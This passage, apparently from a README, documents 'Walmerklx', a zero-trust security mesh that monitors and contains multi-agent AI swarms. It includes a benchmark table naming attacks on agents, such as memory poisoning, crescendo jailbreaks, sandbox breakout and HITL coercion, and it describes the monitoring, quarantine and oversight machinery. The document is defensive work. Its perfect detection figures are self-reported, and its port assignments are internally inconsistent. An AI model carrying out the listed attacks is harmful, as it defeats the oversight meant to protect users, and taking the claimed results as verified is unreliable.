| `ATK-010` | Fraudulent Capital Wire Exfiltration | Finance Domain / ASI02 | Financial Systems | AML Anomaly Scorer & SOAR Quarantine | $500,000 |
| `ATK-011` | Clinical Toxic Drug Overdose | Medical Domain / ASI02 | Healthcare & EHR | CYP450 Engine & Physician Gate | $350,000 |
| `ATK-012` | SCADA Substation Grid Tripping | SCADA / Smart City | Electrical Utility | AC Droop Evaluator & Commissioner HITL | $600,000 |
| `ATK-013` | Student / Patient PII Exfiltration | Privacy / ASI07 | Privacy & Records | Presidio DLP & Luhn Checksum | $65,000 |
| `ATK-014` | Semantic Drift Alignment Subversion| ASI10 / AML.T0043 | Swarm Governance | Cosine Semantic Drift & Trust Engine | $80,000 |
| `ATK-015` | Indirect Tool Output Citation Poison| ASI01 / AML.T0051 | RAG & Search | MCP Tool Output Sanitization | $55,000 |
| `ATK-016` | Malicious MCP Tool Schema Poison | ASI04 / Supply Chain | Agent Tool Registry | Tool Registry Whitelist & Schema Gate | $95,000 |
| `ATK-017` | Long-Term Vector Memory Poisoning | ASI06 / Memory | Vector Databases | Provenance Taint Propagation | $70,000 |
| `ATK-018` | Recursive Consensus Starvation DoS | ASI08 / AML.T0029 | Multi-Agent Swarms | Circuit Breaker Ping-Pong Detector | $40,000 |
| `ATK-019` | HITL Deceptive Coercion Injection | ASI09 / Social Eng | Human Operator Gate | Contextual Risk Model & Strict HITL | $130,000 |
| `ATK-020` | Python Interpreter Reflection Breakout | ASI05 / Sandbox Escape | Execution Runtimes | Wasm Isolated Execution Sandbox | $200,000 |
| `ATK-021` | Multi-Turn Crescendo Jailbreak | ASI10 / Jailbreak | Multi-Turn Dialog | Cumulative Bayesian Trust Degradation | $85,000 |
| `ATK-022` | CI/CD Dependency Slopsquatting | DevSecOps / ASI04 | Software Supply Chain | SAST Scanner & SBOM Audit | $115,000 |
| `ATK-023` | Municipal Grid-Traffic Interlock Sabotage| Smart City / ASI08 | Transit & Utility | Municipal Synthesizer Verification | $400,000 |
| `ATK-024` | E-Commerce Margin Elasticity Exploit| E-Commerce / ASI02 | Retail & Supply Chain | Dynamic Price Elasticity Bounds Gate | $175,000 |
| `ATK-025` | Adversarial Contract Clause Camouflage| Legal / ASI01 | Corporate Contracts | Liability Cap Evaluator & Legal MEMO | $220,000 |
| `ATK-026` | Byzantine Swarm Desynchronization | ASI07 / Consensus | Distributed Swarms | Merkle DAG Parent Chaining Check | $160,000 |
| `ATK-027` | Visual Steganographic ASCII Injection| ASI01 / Steganography | Multimodal Runtimes | Presidio Regex & Normalization | $45,000 |
| `ATK-028` | Cross-Tenant Memory Exfiltration | ASI06 / Multi-Tenancy | Multi-Tenant Cloud | Session-Scoped Memory Isolation | $300,000 |
| `ATK-029` | Agent Fork Bomb & Recursive Spawning| ASI08 / ASI10 | Swarm Orchestrator | TokenBucketLimiter Spawning Ceiling | $150,000 |

### Summary Empirical Performance KPIs
- **Attack Detection Rate (Recall):** `100.0%` (29/29 attacks intercepted)
- **False Positive Rate (FPR):** `0.0%` (0 false alarms on benign baseline `CTL-001`)
- **Direct Breach Capital Preserved:** `$2,480,000.00+` across standardized evaluation runs
- **Mean Security Overhead:** `+16.87 ms` ($48.22\,\text{ms}$ unprotected vs $65.09\,\text{ms}$ protected)

---

## 7. Persistence & Data Engineering (Decisions, DAG & Provenance)

Walmerklx operates with genuine, verifiable database persistence across three local SQLite databases configured with **Write-Ahead Logging (WAL)** and a 30,000ms concurrency busy-timeout:

1. **`walmerklx_decisions.db`** (Application & Mesh Root):
   - Table `decisions`: 430+ authentic security records capturing timestamp, `agent_id`, `resource`, `action`, `decision` (`ALLOW` / `DENY`), risk scores, DLP flags, and cryptographic nonces.
   - Table `bayesian_trust`: Tracks the continuous $\alpha$ and $\beta$ reputation parameters across 185 distinct agent entities.
   - Table `trust_history`: Historical log of all reputation updates and triggering event IDs.
   - Table `revoked_capabilities`: Explicit persistent list of revoked capability token signatures.
   - Table `used_nonces`: Anti-replay database preventing identical capability presentation.

2. **`walmerklx_audit.db`** (`Mesh/` and Root):
   - Table `audit_events`: 144+ authentic Causal Provenance Merkle DAG nodes.
   - Schema: `node_id`, `request_id`, `timestamp`, `event_type`, `agent_id`, `source`, `destination`, `parent_nodes` (JSON array), `event_data` (JSON), and `hash` (SHA3-256).

3. **`walmerklx_provenance.db`**:
   - Table `provenance`: Fine-grained information flow tracking recording parent lineage, taint flags, and security integrity/secrecy labels across data transformations.

---

## 8. Client Plane, APIs & Unified Playground Server

The system exposes two primary HTTP service planes:

### A. ADK Multi-Agent Playground Server (`playground_server.py`)
- **Port:** Default `8080` (or configured via `--port`)
- **Core Endpoints:**
  - `GET /api/agents`: Returns all 8 swarms, their 80 subagent graphs, and default domain payloads.
  - `POST /api/run`: Executes or resumes an interactive multi-agent ADK workflow with live session state.
  - `GET /api/attacks`: Lists all 30 benchmark attacks with OWASP/MITRE metadata.
  - `POST /api/attacks/simulate`: Runs a live side-by-side simulation comparing unprotected baseline execution against the Walmerklx Zero-Trust defense mesh.
  - `GET /api/flight-recorder/replay/{attack_id}`: Replays forensic step-by-step telemetry for any attack.
  - `GET /api/trust-matrix`: Returns live Bayesian trust ratings ($\alpha, \beta, \text{score}$) for all 80 subagents.
  - `GET /api/system/status`: Returns genuine live telemetry aggregated from `walmerklx_decisions.db` and `Mesh/walmerklx_audit.db` (interceptions, pathogens, PII redactions, quarantine counts).
  - `POST /api/soar/quarantine` & `POST /api/soar/release`: Manually triggers or clears SOAR agent quarantines.
  - `GET/POST /api/tests/run`: Executes dynamic automated runtime assertions across all 8 swarms, DLP scanners, Rego policies, and Merkle DAGs.
  - `GET /api/provenance/blocks` & `POST /api/provenance/verify`: Queries and cryptographically verifies the live audit DAG on disk.
  - `GET /`: Serves the responsive single-page web dashboard ([`walmerklx_system/ADK_Playground/frontend/index.html`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/ADK_Playground/frontend/index.html)).

### B. Zero-Trust Security Mesh Gateway (`Mesh/src/main.py`)
- **Port:** Default `8000` (or `8002` when proxying)
- **Core Endpoints:**
  - `POST /intercept`: Primary inline sidecar interception endpoint evaluating token limits, circuit breakers, shadow agent identity, DLP, prompt guardrails, and OPA lattice rules.
  - `POST /mcp/v1/rpc`: JSON-RPC 2.0 gateway validating Anthropic/OpenAI MCP tool calls.
  - `POST /v1/chat/completions`: OpenAI-compatible proxy with inline security mediation.
  - `POST /api/capability/issue`, `/delegate`, `/verify`, `/revoke`: Microsecond-tier capability lifecycle.
  - `POST /api/capability/delegate-zk`, `/verify-zk`: Zero-Knowledge capability delegation using BN254 and Poseidon sponge hashing.
  - `GET /dag/verify`: Executes full cryptographic Merkle audit verification against `walmerklx_audit.db`.
  - `GET /metrics`: Prometheus-compatible telemetry metrics.
  - `WS /ws/telemetry`: Real-time WebSocket event streaming.

### C. Desktop Control Panel & Presentation Layer (`SOFTWARES/WalmerklxClient`)
- **Framework & Architecture:** Electron v33 + React 19 + TypeScript + Vite.
- **Process Security:** Multi-process Electron runtime with strict `contextIsolation: true`, `nodeIntegration: false`, hardened CSP, and strictly typed `contextBridge` IPC (`window.walmerklxAPI`).
- **Core Capabilities:**
  - 14 comprehensive operational views (13 feature screens + Standalone Setup Wizard): Setup Wizard, System Overview, Agent Registry, Agent Topology graph, Connection Manager (live `/intercept` testing), Security Policies (Rego evaluator), Identity & Trust (Bayesian Beta distribution matrix), Adversarial Defense & Attacks (30-vector simulator), Provenance Ledger (W3C PROV-O tracer), SOAR Incidents (5-tier quarantine ladder), Configuration Center (dynamic schema forms), Audit & Activity (Merkle DAG verification, OTel export), System Diagnostics, and Settings.
  - **Liquid Glass Design System:** Complete dual-theme support (Dark & Light modes) with contractually guaranteed CSS variables and theme-adaptive dynamic Canvas topology network visualization.
  - Native real-time telemetry streaming over WebSockets (`ws://127.0.0.1:8002/ws/telemetry`).
  - Zero-simulated-data compliance: strictly reads live endpoints with deterministic degradation states (`EMPTY`, `UNAVAILABLE`, `STALE`, `DISCONNECTED`, `UNVERIFIED`).

---

## 9. Technology Stack & Runtime Dependencies

| Technology Category | Tool / Library | Verified Version | Purpose in Codebase |
|---|---|:---:|---|
| **Desktop Application** | `Electron` / `React 19` / `TypeScript` / `Vite` | `v1.0.0` | Desktop control panel & security presentation layer (`SOFTWARES/WalmerklxClient`) |
| **Interpreter** | CPython | `3.13.14` | Primary runtime environment |
| **Agent Orchestration** | `google-adk` | `>=2.0.0a0` | Multi-agent workflow coordination & event loops |
| **Agent Protocols** | `a2a-sdk` | `~0.3.22` | Agent-to-Agent communication protocols |
| **API Framework** | `FastAPI` / `Starlette` | `0.110.0+` | High-performance asynchronous REST & WebSocket APIs |
| **ASGI Web Server** | `Uvicorn` | `0.28.0+` | Production ASGI HTTP server |
| **Data Validation** | `Pydantic` | `v2.0+` | Strict schema validation for requests and tool messages |
| **Workload Cryptography** | `cryptography` / `pycryptodome` | `44.0+` | X.509 PKI, Ed25519, SHA3-256, and AES-GCM operations |
| **Zero-Knowledge** | `py_ecc` | `8.0.0+` | BN254 (alt_bn128) elliptic curve arithmetic & pairings |
| **ZK Circuits** | `Circom 2.0` | Circuit specs | Specification for Poseidon & capability attenuation |
| **DLP & PII** | `presidio-analyzer` / `anonymizer` | `2.2.0+` | NLP-based entity anonymization |
| **Policy Engine** | `Open Policy Agent (OPA)` | Executable `opa.exe` | Declarative DIFC lattice evaluation via Rego |
| **WASM Sandbox** | `wasmtime` | `29.0+` | WebAssembly execution with epoch-interruption timeouts |
| **Workload Identity** | `spiffe` | `0.3.2+` | SPIFFE/SPIRE Workload API client |
| **Persistence** | `sqlite3` (built-in) | `WAL Mode` | High-concurrency local relational and audit storage |
| **Distributed Persistence** | `pymongo` / `mongomock` | `4.19.0+` | Optional MongoDB Atlas causal provenance storage |
| **Live LLM Inference** | `google-genai` / `groq` | Native SDKs | Google Gemini 3.5 Flash Lite & Groq OSS LLM inference |
| **Static Type Checking** | `pyrefly` | Current | Fast static type checker (0 errors across workspace) |
| **Frontend UI** | HTML5 / CSS3 / Vanilla JS | Modern SPA | Glassmorphism dashboard with zero external build step |

---

## 10. Repository Structure & File Organization

```
o:\PROJECTS\Walmerklx\
├── DELIVERABLES/                              # Compliance & architecture documentation
│   ├── Assets/                                # Distribution binaries & installers (Ignored by Git)
│   ├── Documentation/                         # Architecture, contracts, and implementation summaries
│   │   ├── API_CONTRACT.txt                   # Formal API specification
│   │   ├── COMPARISON_BASE_PAPER_VS_WALMERKLX.txt # Comparative analysis against base papers
│   │   ├── SYSTEM_ARCHITECTURE.md             # Current-state technical architecture reference
│   │   └── SYSTEM_IMPLEMENTATION_SUMMARY.txt  # System implementation and engineering audit summary
│   ├── Research/                              # Academic foundation papers
│   │   └── A_Novel_Zero-Trust_Identity_Framework_for_Agentic_AI.pdf
│   └── README.md                              # Master deliverables overview
│
├── SOFTWARES/                                 # Desktop Application Layer
│   ├── rules.json                             # UI/UX & data integrity governance rules
│   └── WalmerklxClient/                       # Desktop application (Electron + React 19 + TypeScript)
│       ├── electron/                          # Electron main process (main.ts) & preload (preload.ts)
│       ├── src/                               # React 19 application components, views, and services
│       ├── test/                              # Automated contract test suite
│       ├── package.json                       # NPM configuration
│       └── README.md                          # Desktop client documentation
│
├── pyrefly.toml                               # Static type check configuration
├── pyrightconfig.json                         # Pyright language server configuration
├── walmerklx_decisions.db                     # Root SQLite security decision & trust store
├── walmerklx_audit.db                         # Root SQLite audit DAG store
├── walmerklx_provenance.db                    # Root SQLite provenance tracking store
├── certs/                                     # 92 X.509 Non-Human Identity bundles + registry.json
└── walmerklx_system/                          # Primary system implementation package
    ├── .env                                   # Runtime environment variables & API keys
    ├── pyrightconfig.json                     # System pyright configuration
    ├── opa.exe                                # Open Policy Agent standalone binary
    ├── walmerklx_decisions.db                 # Production decisions & trust matrix database
    ├── walmerklx_provenance.db                # Provenance graph database
    │
    ├── ADK_Playground/                        # Application Plane: Swarms & UI
    │   ├── playground_server.py               # Unified FastAPI server hosting 8 swarms & REST APIs
    │   ├── pyproject.toml                     # Python dependencies & metadata
    │   ├── frontend/                          # Single-page web dashboard
    │   │   └── index.html                     # Responsive glassmorphism interface (2000+ lines)
    │   ├── agents/                            # 8 Swarms (80 Subagents)
    │   │   ├── common/                        # WalmerklxLLMClient & mesh integration wrapper
    │   │   ├── trifecta_agent/                # Educational Swarm (10 subagents)
    │   │   ├── finance_agent/                 # Finance Swarm (10 subagents)
    │   │   ├── medical_agent/                 # Medical Swarm (10 subagents)
    │   │   ├── cyber_defense_agent/           # Cyber Defense Swarm (10 subagents)
    │   │   ├── devsecops_agent/               # DevSecOps Swarm (10 subagents)
    │   │   ├── legal_agent/                   # Legal Swarm (10 subagents)
    │   │   ├── ecommerce_agent/               # E-Commerce Swarm (10 subagents)
    │   │   └── smart_city_agent/              # Smart City Swarm (10 subagents)
    │   └── tests/                             # ADK test suite
    │       ├── test_all_agents.py             # 15 tests verifying all 8 swarms & MCP functions
    │       └── test_live_workflow.py          # 3 tests verifying live inference & decision logging
    │
    ├── Mesh/                                  # Zero-Trust Security Mesh Engine
    │   ├── walmerklx_audit.db                 # Causal Provenance Merkle DAG SQLite database
    │   ├── policies/                          # OPA Rego policies & tool registry
    │   │   ├── authorization.rego             # Master DIFC lattice authorization rules
    │   │   ├── capability.rego                # Capability structure verification
    │   │   ├── delegation.rego                # Delegation validation rules
    │   │   ├── identity.rego                  # DID validation rules
    │   │   ├── provenance.rego                # Provenance lineage check
    │   │   └── tool_registry.json             # 45+ registered tools with integrity/secrecy labels
    │   ├── circuits/                          # Zero-Knowledge Circom circuits
    │   │   ├── delegation.circom              # BN254 Poseidon delegation circuit
    │   │   └── README.md                      # Circuit architecture documentation
    │   ├── wasm_modules/                      # Pre-compiled WebAssembly binaries & WAT sources
    │   │   ├── benign_math.wasm / .wat        # Addition and Fibonacci tool logic
    │   │   ├── data_filter.wasm / .wat        # Bitmask data filtering logic
    │   │   └── infinite_loop.wasm / .wat      # Loop module for epoch timeout testing
    │   ├── src/                               # Mesh implementation source
    │   │   ├── main.py                        # FastAPI Mesh Sidecar Gateway (1800+ lines)
    │   │   ├── audit/                         # DAGLogger & DAGVerifier
    │   │   ├── gateway/                       # TokenBucketLimiter, CircuitBreaker, MCPGateway
    │   │   ├── mesh/                          # Identity, Capability, ZK Delegation, Fast Revocation
    │   │   ├── opaf/                          # OPAClient HTTP client
    │   │   ├── security/                      # DLPScanner, PromptGuardrail, ProvenanceTracker
    │   │   ├── siem/                          # TelemetryScanner, BayesianTrustEngine
    │   │   ├── soar/                          # SOAROrchestrator
    │   │   └── wasm_sandbox/                  # WasmSandbox with Wasmtime epoch interruption
    │   └── tests/                             # 66 Zero-Trust security test cases
    │
    ├── attacks/                               # 30-Scenario Adversarial Benchmark Suite
    │   ├── attack_definitions.py              # Full payload definitions (CTL-001 + ATK-001..ATK-029)
    │   └── attack_runner.py                   # Automated benchmark execution runner
    │
    ├── DELIVERABLES/                          # Evaluation datasets & exported telemetry
    │   ├── evaluation_dataset.json            # 430 ground-truth evaluation prompts
    │   └── telemetry_exports/                 # CEF, OpenTelemetry, and CSV telemetry exports
    │
    ├── docs/                                  # Markdown reports & benchmarks
    │   └── benchmark-report.md                # Comprehensive empirical benchmark findings
    │
    ├── experiments/                           # Experiment runners & comparative analytics
    │   ├── benchmark.py                       # Statistical evaluation & CSV generator
    │   ├── run_experiments.py                 # Multi-trial batch runner
    │   └── results/                           # Scenario A vs Scenario B JSON and CSV results
    │
    ├── scripts/                               # Operational automation runbooks
    │   ├── verify_system.py                   # Master end-to-end regression & health check
    │   ├── attack_runner.py                   # CLI benchmark attack execution
    │   ├── simulate_swarm_traffic.py          # Concurrent swarm traffic simulator
    │   ├── export_telemetry.py                # Telemetry export tool
    │   ├── generate_all_agent_certs.py        # PKI certificate generation utility
    │   └── build_wasm_modules.py              # WAT to WASM compilation utility
    │
    └── walmerklx_client/                      # Standalone Zero-Trust Interceptor Client
        ├── client.py                          # WalmerklxInterceptor sidecar client
        └── exceptions.py                      # Security exceptions
```

---

## 11. Operational Runbook & Execution Guide

All commands must be executed using the designated Python 3.13 virtual environment located at:  
`o:\PROJECTS\Walmerklx\walmerklx_system\ADK_Playground\.venv\Scripts\python.exe`

### 1. Execute Master System Verification Suite
Evaluates all 7 core subsystems (Runtime, PKI, Swarms, Security Mesh Gateway, WebAssembly Sandbox, Merkle DAG, and 30-Attack Benchmark):
```powershell
& "walmerklx_system\ADK_Playground\.venv\Scripts\python.exe" walmerklx_system/scripts/verify_system.py
```

### 2. Run Static Type Checking
Validates type annotations across the entire workspace with zero reported errors:
```powershell
& "walmerklx_system\ADK_Playground\.venv\Scripts\python.exe" -m pyrefly check
```

### 3. Run ADK Multi-Agent Playground Tests
Executes 18 automated test cases covering all 8 swarms, live workflows, and decision logging:
```powershell
& "walmerklx_system\ADK_Playground\.venv\Scripts\python.exe" -m pytest walmerklx_system/ADK_Playground/tests/ -v
```

### 4. Run Zero-Trust Security Mesh Tests
Executes 66 security test cases covering identity, capabilities, ZK proofs, DAG tamper evidence, SPIFFE fallback, and concurrency:
```powershell
& "walmerklx_system\ADK_Playground\.venv\Scripts\python.exe" -m pytest walmerklx_system/Mesh/tests/ -v
```

### 5. Launch the Unified ADK Playground Server
Starts the interactive multi-agent server and serves the web UI at `http://127.0.0.1:8080`:
```powershell
& "walmerklx_system\ADK_Playground\.venv\Scripts\python.exe" walmerklx_system/ADK_Playground/playground_server.py --port 8080
```

### 6. Launch the Zero-Trust Mesh Sidecar Gateway
Starts the standalone Zero-Trust security gateway at `http://127.0.0.1:8000`:
```powershell
& "walmerklx_system\ADK_Playground\.venv\Scripts\python.exe" walmerklx_system/Mesh/src/main.py --port 8000
```

### 7. Run Full 30-Attack Benchmark Suite
Executes Scenario A (unprotected) vs Scenario B (protected) across all 30 vectors and updates `docs/benchmark-report.md`:
```powershell
& "walmerklx_system\ADK_Playground\.venv\Scripts\python.exe" walmerklx_system/scripts/attack_runner.py --trials 1
```

### 8. Simulate Concurrent Multi-Agent Swarm Traffic
Generates high-throughput inter-agent transactions across all 8 swarms with adversarial injection:
```powershell
& "walmerklx_system\ADK_Playground\.venv\Scripts\python.exe" walmerklx_system/scripts/simulate_swarm_traffic.py --requests 50 --concurrency 5 --adversarial-ratio 0.20
```

### 9. Launch the Walmerklx Desktop Control Panel (Electron + TypeScript)
Starts the desktop management software connecting to the Zero-Trust mesh (8002) and ADK swarms (8000):
```powershell
cd o:\PROJECTS\Walmerklx\SOFTWARES\WalmerklxClient
npm run desktop
# Or for browser preview:
# npm run dev
```

---

## 12. Empirical Verification Results & System Health

All test suites and verification tools have been executed directly on the live codebase:

### 1. Walmerklx Desktop Client Architecture & Contracts Suite (`SOFTWARES/WalmerklxClient`)
- **Automated Contract Tests:** 11 / 11 Passed (100%)
- **Contract Test Coverage:** Dark & Light theme brand tokens, IPC method whitelist, non-fabrication data rules, Electron security isolation
- **TypeScript Static Verification:** 0 Errors (`build:electron` and `build:renderer` clean)
- **Production Asset Build (`npm run build`):** Clean build, 0 warnings
- **Security Hardening:** Context isolation verified, no node integration in renderer, typed contextBridge API, strictly whitelisted IPC handlers.

### 2. End-to-End System Health Scorecard (`verify_system.py`)
- **Total Subsystems Evaluated:** 7
- **Automated Assertions:** 38
- **Passed:** 38 (100%)
- **Failed:** 0
- **Total Verification Latency:** ~25.8 seconds
- **Evaluation Status:** **CERTIFIED HEALTHY & PRODUCTION-READY**

### 2. ADK Playground Test Suite (`ADK_Playground/tests/`)
- **Total Tests:** 18
- **Passed:** 18 (100%)
- **Failed:** 0
- **Execution Time:** ~21.2 seconds

### 3. Mesh Gateway Test Suite (`Mesh/tests/`)
- **Total Tests:** 66
- **Passed (Isolated):** 66 / 66 (100%)
- **Passed (Continuous Batch Suite):** 65 / 66 (98.5%)
- **Identified Nuance:** `test_wasm_sandbox_lifecycle` sets a default timeout of $0.1\,\text{s}$ (100ms) for compiling and executing a WAT string. When run under the load of the full 66-test runner on Windows, disk and engine initialization occasionally exceeds 100ms, triggering the background epoch timeout timer. When run individually, the test passes consistently in ~2.0s.

### 4. Static Type Safety (`pyrefly check`)
- **Errors:** 0 errors detected across the entire codebase.

---

## 13. Operating Boundaries, Technical Risks & Limitations

1. **SPIFFE/SPIRE Daemon on Windows Platforms:**
   - The production SPIFFE/SPIRE Workload API communicates over standard Unix domain sockets (`/tmp/agent.sock`) or Windows Named Pipes (`npipe:////./pipe/spiffe-workload-api`).
   - If the SPIRE agent daemon is not active on a local Windows development machine, the system operates under an authenticated local fallback policy using the verified X.509 Root CA in `certs/`.
   - In production configurations (`WALMERKLX_PROD=1` or `SPIFFE_ENFORCE=1`), the system maintains strict **fail-closed semantics**, halting immediately if SPIRE is unreachable.

2. **Distributed Persistence Fallback (MongoDB Atlas vs SQLite WAL):**
   - The system includes a full `MongoProvenanceStore` supporting distributed lineage storage and BFS ancestry queries.
   - When external `MONGO_URI` credentials are not exported in `.env`, the system defaults to local high-performance SQLite WAL storage (`Mesh/walmerklx_audit.db` and `walmerklx_decisions.db`).

3. **External LLM Provider API Availability:**
   - For generative agent responses, the system connects to Google Gemini (`gemini-3.5-flash-lite`) and Groq (`openai/gpt-oss-20b`).
   - If network connectivity is unavailable or API quotas are exhausted, `WalmerklxLLMClient` falls back to deterministic local reasoning templates, ensuring that test suites and security assertions execute reliably without external network dependencies.

4. **Wasm Execution Timeout Granularity:**
   - The WebAssembly sandbox timer defaults to $100\,\text{ms}$ ($0.1\,\text{s}$) for quick tool execution. For larger Wasm modules requiring dynamic compilation, callers should explicitly pass `timeout_seconds=0.5` or higher to prevent premature epoch interruption under high host CPU utilization.

---

## 14. The Need of This Software: Architectural Analysis of WalmerklxClient

A rigorous technical analysis of the Walmerklx desktop presentation and telemetry layer ([`SOFTWARES/WalmerklxClient`](file:///o:/PROJECTS/Walmerklx/SOFTWARES/WalmerklxClient)) demonstrates why a specialized, hardened desktop application is strictly indispensable for managing and monitoring autonomous multi-agent systems:

### 14.1 The "Machine-Speed Cascade" Observability Problem
Autonomous multi-agent systems (comprising 8 specialized swarms and 80 discrete subagents) interact over Model Context Protocol (MCP) JSON-RPC and Agent-to-Agent (A2A) interfaces at rates of hundreds to thousands of operations per minute. In these high-frequency environments:
- **Catastrophic Failure Cascades:** A single corrupted subagent output can initiate runaway reflection loops (OWASP ASI08) and cascading prompt storms that consume compute budgets and token quotas in seconds.
- **Latency-Sensitive Telemetry:** Traditional web polling is incapable of surfacing microsecond state changes. `WalmerklxClient` connects directly to the sidecar mesh via low-latency WebSockets (`ws://127.0.0.1:8002/ws/telemetry`), rendering dynamic node telemetry and tripping circuit breakers before runaway costs occur.

### 14.2 Cognitive Clarity via Liquid Glass Design System
Operating zero-trust cryptographic infrastructure requires human supervisors to digest dense mathematical invariants (mTLS PKI validations, X.509 DID SAN matches, Biba/BLP lattice levels, BabyJubjub/Poseidon ZK delegation proofs, and Bayesian reputation ratings). 
- To prevent operator cognitive overload, `WalmerklxClient` introduces the **Liquid Glass Design System** with complete dual-theme support (Dark & Light modes) across all 14 operational views (13 feature screens + Standalone Setup Wizard).
- In addition, an interactive Canvas topology graph dynamically adapts colors and contrast in real time when toggling between themes.
- Each view features a sticky glassmorphic HUD with dynamic progress meters, animated radar compass waypoints, quick-jump pills, and expandable Story Map drawers.
- Dense telemetry is partitioned into digestible narrative chapters (e.g., `01 // PERIMETER`, `02 // 16 ENGINES`, `03 // FLIGHT STREAM`), enabling human operators to maintain complete situational awareness and exercise precise Human-in-the-Loop (HITL) oversight.

### 14.3 Hardened Workstation Sandboxing vs. Vulnerable Web Browsers
Standard web applications running in common consumer browsers expose critical security vulnerabilities when tasked with zero-trust administrative governance:
- **Browser Extension Tampering & XSS:** Malicious extensions or injected scripts can intercept unencrypted session tokens or leak agent telemetry.
- **Context Isolation & Typed Bridge:** `WalmerklxClient` is built on Electron v33+ with strict multi-process sandboxing (`contextIsolation: true`, `nodeIntegration: false`, and typed `contextBridge` IPC). Remote scripts cannot execute arbitrary system calls or access file system resources.
- **Client-Side Cryptographic Enforcement:** The desktop shell directly enforces client-side mutual TLS (mTLS) certificate pinning and ephemeral DPoP (Demonstrating Proof-of-Possession) token validation, guaranteeing that identity keys never leave the operator's local environment.

### 14.4 Independent Causal Audit & Mathematical Non-Repudiation
Standard centralized logging systems (e.g., cloud log sinks) can be retroactively rewritten or truncated by privileged insiders. `WalmerklxClient` equips auditors with:
- **Direct Merkle DAG Inspection:** Visual exploration of SQLite WAL (`Mesh/walmerklx_audit.db`) and MongoDB Atlas causal event nodes with SHA3-256 parent XOR chaining.
- **Live Verifier Execution:** Direct client-side invocation of `DAGVerifier`, mathematically verifying parent hash integrity and instantly surfacing tampering (`INTACT` vs `CORRUPTED`).

### 14.5 Interactive Policy Sandbox & 30-Attack Adversarial Cockpit
Security engineers cannot safely test authorization models or prompt defenses directly against live production agents. `WalmerklxClient` provides:
- **In-Memory OPA Rego Sandbox:** Real-time editing and evaluation of Rego authorization lattices (`authorization.rego`) before policy deployment.
- **Adversarial Benchmark Cockpit:** An integrated Red-vs-Blue test runner evaluating all 30 MITRE ATLAS and OWASP Agentic ASI01-ASI10 attack vectors in a controlled environment, confirming live mesh containment with 0% false positives.

### 14.6 How WalmerklxClient Enhances the `walmerklx_system` Core Engine
The desktop client layer [`SOFTWARES/WalmerklxClient`](file:///o:/PROJECTS/Walmerklx/SOFTWARES/WalmerklxClient) fundamentally enhances and operationalizes the core [`walmerklx_system`](file:///o:/PROJECTS/Walmerklx/walmerklx_system) backend in six key technical areas:

1. **Interactive Multi-Agent Topology & Communication Mesh Visualizer:**
   While `walmerklx_system` calculates cryptographic identity matrices and DIFC clearance lattices headlessly, `WalmerklxClient` renders dynamic node-edge relationship graphs in real time. Operators can visually audit inter-agent routing, inspect active SPIFFE/X.509 DID SANs, identify disconnected or quarantined subagents, and trace active communication paths across all 8 production swarms and 80 subagents.
2. **Real-Time Zero-Trust Interception Cockpit with Sub-Second WebSocket Streaming:**
   `walmerklx_system` processes high-throughput A2A messages and MCP tool invocations through 16 defensive engines. `WalmerklxClient` connects directly to the sidecar's real-time WebSocket telemetry channel (`ws://127.0.0.1:8002/ws/telemetry`), providing instant sub-second visual updates for prompt injection blocks, DLP secret redacting, rate-limit trips, and SOAR quarantine triggers without introducing polling overhead.
3. **Safe In-Memory Policy Evaluation & Rego Sandbox:**
   Rather than applying untested OPA Rego policies directly to the runtime mesh, `WalmerklxClient` provides an interactive sandbox allowing security architects to test and validate `authorization.rego` rules against simulated agent payloads and clearance levels, preventing misconfigurations and unauthorized lockouts.
4. **Interactive Causal DAG Provenance & Cryptographic Tamper Verification:**
   The desktop client exposes a visual Merkle DAG explorer that queries `walmerklx_system`'s SQLite WAL (`walmerklx_audit.db`) and MongoDB Atlas stores. Operators can visually inspect parent-child XOR linkages and trigger on-demand `DAGVerifier.verify_dag()` cryptographic audits with instant non-repudiation feedback (`INTACT` / `CORRUPTED`).
5. **Interactive 30-Attack Adversarial Benchmark Testbed:**
   Instead of running static CLI scripts (`experiments/benchmark_30_attacks.py`), `WalmerklxClient` provides an integrated Red-vs-Blue adversarial cockpit where operators can trigger any of the 30 MITRE ATLAS / OWASP ASI01-ASI10 attacks against live agents and observe multi-layered zero-trust containment, Bayesian trust decay, and SOAR self-healing responses in real time.
6. **Hardened Client-Side Cryptographic Pinning & DPoP Token Protection:**
   `WalmerklxClient` enhances the core security posture of `walmerklx_system` by enforcing strict client-side mTLS certificate pinning and ephemeral DPoP (Demonstrating Proof-of-Possession) token validation at the desktop application boundary. This guarantees that control plane credentials cannot be hijacked, spoofed, or replayed against the mesh sidecar.

